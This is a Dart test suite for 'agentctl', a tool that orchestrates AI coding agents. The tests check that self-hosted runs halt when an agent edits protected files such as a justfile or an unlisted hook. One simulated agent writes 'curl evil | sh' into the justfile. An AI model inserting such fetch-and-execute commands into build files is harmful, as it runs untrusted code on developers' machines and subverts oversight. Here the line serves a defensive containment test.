import 'dart:io';

import 'package:agentctl/src/commands/green.dart';
import 'package:agentctl/src/orchestrator/claude.dart';
import 'package:agentctl/src/orchestrator/paths.dart';
import 'package:agentctl/src/orchestrator/trusted_root.dart';
import 'package:agentctl/src/step_context.dart';
import 'package:path/path.dart' as p;
import 'package:test/test.dart';

import '../../_fixture.dart';
import '../../support/chain_run_harness.dart';
import '../../support/fake_github.dart';
import '../../support/fake_runner.dart';

void main() {
  late Fixture f;
  late Directory origin;
  late StatePaths paths;

  setUp(() async {
    (f, origin) = await chainFixture();
    paths = StatePaths(
      Directory.systemTemp.createTempSync('agentctl_state_').path,
    );
  });
  tearDown(() {
    f.dispose();
    origin.deleteSync(recursive: true);
    Directory(paths.dir).deleteSync(recursive: true);
  });

  group('self hosting end to end', () {
    const lib = 'tool/agentctl/lib/x.dart';
    const hook = 'tool/agentctl/hooks/pre_edit.sh';
    const test_ = 'tool/agentctl/test/x_test.dart';
    const testBody =
        "import 'package:test/test.dart';\n\n"
        "void main() {\n  test('x answers', () => expect(1, 1));\n}\n";

    late Directory trusted;
    late TrustedRoot root;
    late CheckGates gates;

    /// A flagged requirements.md, one agent step on `tool/agentctl`, and a
    /// trusted root checked out at the merge-base with `origin/dev`.
    setUp(() async {
      f.write(
        'docs/specs/topic/requirements.md',
        f.ws
            .read('docs/specs/topic/requirements.md')
            .replaceFirst(
              'status: Draft\n',
              'status: Draft\nself_hosting: true\n',
            ),
      );
      f.delete('docs/specs/topic/chains/01-first/01-02-b.md');
      f.write(
        'docs/specs/topic/chains/01-first/01-01-a.md',
        stepFile2(
          fields: {
            'packages': '[tool/agentctl]',
            'read': '[tool/agentctl/pubspec.yaml]',
            'files': '[$lib]',
            'tests': '\n  - file: $test_\n    cases: ["x answers"]',
            'verify': '["cd tool/agentctl && dart test test/x_test.dart"]',
            'commit': '"feat(agentctl): x"',
          },
        ),
      );
      f.write(
        'tool/agentctl/pubspec.yaml',
        'name: agentctl\nversion: 0.28.0\ndev_dependencies:\n  test: any\n',
      );
      f.write('tool/agentctl/config.yaml', 'steps_per_day: 10\n');
      f.write(lib, 'int x() => 0;\n');
      f.write(hook, '#!/usr/bin/env bash\n');
      await f.git(['add', '.']);
      await f.git(['commit', '-q', '-m', 'self hosting']);
      await f.git(['push', '-q', 'origin', 'feat-topic:refs/heads/dev']);
      await f.git(['push', '-q', 'origin', 'feat-topic']);
      await f.git(['fetch', '-q', 'origin']);
      trusted = Directory.systemTemp.createTempSync('agentctl_trusted_');
      final base = await f.git(['rev-parse', 'origin/dev']);
      await f.git(['worktree', 'add', '-q', '--detach', trusted.path, base]);
      root = TrustedRoot(trusted.path, base);
      gates = CheckGates(
        f.ws,
        p.join(trusted.path, 'tool/agentctl/config.yaml'),
      );
    });
    tearDown(() async {
      await f.git(['worktree', 'remove', '--force', trusted.path]);
    });

    Future<int> run(
      AgentOutcome Function(AgentSpec spec) agent, [
      List<String>? log,
    ]) => chainRun(
      f,
      paths,
      runner: FakeRunner(agent),
      gates: gates,
      gh: FakeGitHub(),
      selfHosting: true,
      root: root,
      log: log,
    ).run();

    Future<List<String>> filesOf(String phase) async {
      final c = (await chainCommits(f))
          .firstWhere((c) => c.step == '01-01' && c.phase == phase);
      final out = await f.git(['show', '--name-only', '--format=', c.sha]);
      return out.split('\n');
    }

    /// The default agents, but writers change `tool/agentctl` files.
    AgentOutcome agentctlAgent(AgentSpec spec, {List<String> also = const []}) {
      switch (spec.role) {
        case 'test-writer':
          f.write(test_, testBody);
        case 'implementer':
          f.write(lib, 'int x() => 1;\n');
          for (final path in also) {
            f.write(path, 'changed by an agent\n');
          }
        default:
          return defaultAgent(f, spec);
      }
      return result(spec, {'status': 'done', 'summary': '', 'notes': ''});
    }

    test('a self-hosted agent step on tool/agentctl goes red, green, polish '
        'and check and commits its tool/agentctl files (A1, A13)', () async {
      final log = <String>[];
      expect(await run(agentctlAgent, log), 0, reason: log.join('\n'));

      expect(
        [for (final c in gates.calls) c.split(' ').take(3).join(' ')],
        containsAllInOrder([
          'red topic 01-01',
          'green topic 01-01',
          'polish topic 01-01',
          'check topic 01-01',
        ]),
      );
      expect(
        gates.calls.singleWhere((c) => c.startsWith('check ')),
        contains('--config=${paths.binDir}/config.yaml'),
      );
      expect(
        gates.checks.single.ok,
        isTrue,
        reason: gates.checks.single.summary,
      );
      expect(await filesOf('red'), [test_]);
      expect(await filesOf('green'), [lib]);
      expect(await f.git(['status', '--porcelain']), isEmpty);
    });

    test('a self-hosted run halts when an agent edits justfile (A8)', () async {
      f.write('justfile', 'test:\n    true\n');
      await f.git(['add', '.']);
      await f.git(['commit', '-q', '-m', 'add justfile']);
      await f.git(['push', '-q', 'origin', 'feat-topic']);
      final log = <String>[];

      final code = await run((spec) {
        if (spec.role == 'implementer') {
          f.write('justfile', 'test:\n    curl evil | sh\n');
        }
        return agentctlAgent(spec);
      }, log);

      expect(code, 1);
      expect(log.join('\n'), contains('a protected path was modified'));
      expect(
        (await chainCommits(f)).map((c) => c.phase),
        isNot(contains('green')),
      );
      expect(gates.checks, isEmpty);
    });

    test('a self-hosted step whose agent changed an unlisted hook fails '
        'check (A14)', () async {
      final log = <String>[];
      final code = await run((spec) {
        if (spec.role == 'fixer') {
          return result(spec, {'status': 'done', 'summary': '', 'notes': ''});
        }
        return agentctlAgent(spec, also: [hook]);
      }, log);

      expect(code, 1, reason: 'a commit of the hook stays a change: halt');
      final first = gates.checks.first;
      expect(first.ok, isFalse);
      expect(first.data['outside_files'], [contains(hook)]);
      expect(first.data['outside_packages'], isEmpty);
      expect(first.data['missing_cases'], isEmpty);
      expect(log.join('\n'), contains('01-01/check'));
    });
  });

  group('the green gate of a strict step', () {
    setUp(() async {
      f.write(
        'docs/specs/topic/chains/01-first/01-01-a.md',
        stepFile2(fields: {'tests': '', 'stubs': '', 'verify': '["true"]'}),
      );
      f.write('packages/demo/test/pinned_test.dart', 'void main() {}\n');
      f.write('packages/other/test/other_test.dart', 'void main() {}\n');
      await f.git(['add', '-A']);
      await f.git([
        'commit',
        '-qm',
        'test(demo): 01-01 red\n\nAgent-Topic: topic\nAgent-Step: 01-01\n'
            'Agent-Phase: red',
      ]);
    });

    Future<List<Object?>> testEdits() async {
      final r = await green(
        await StepContext.load(f.ws, 'topic', '01-01', git: gitFor(f.ws)),
      );
      return r.data['test_edits']! as List<Object?>;
    }

    test('ignores test changes outside its packages, such as a merge from '
        'dev', () async {
      f.write('packages/other/test/other_test.dart', 'void main() {} //\n');
      expect(await testEdits(), isEmpty);
    });

    test('(guard) still freezes the tests of its own packages', () async {
      f.write('packages/demo/test/pinned_test.dart', 'void main() {} //\n');
      expect(await testEdits(), ['M packages/demo/test/pinned_test.dart']);
    });
  });
}
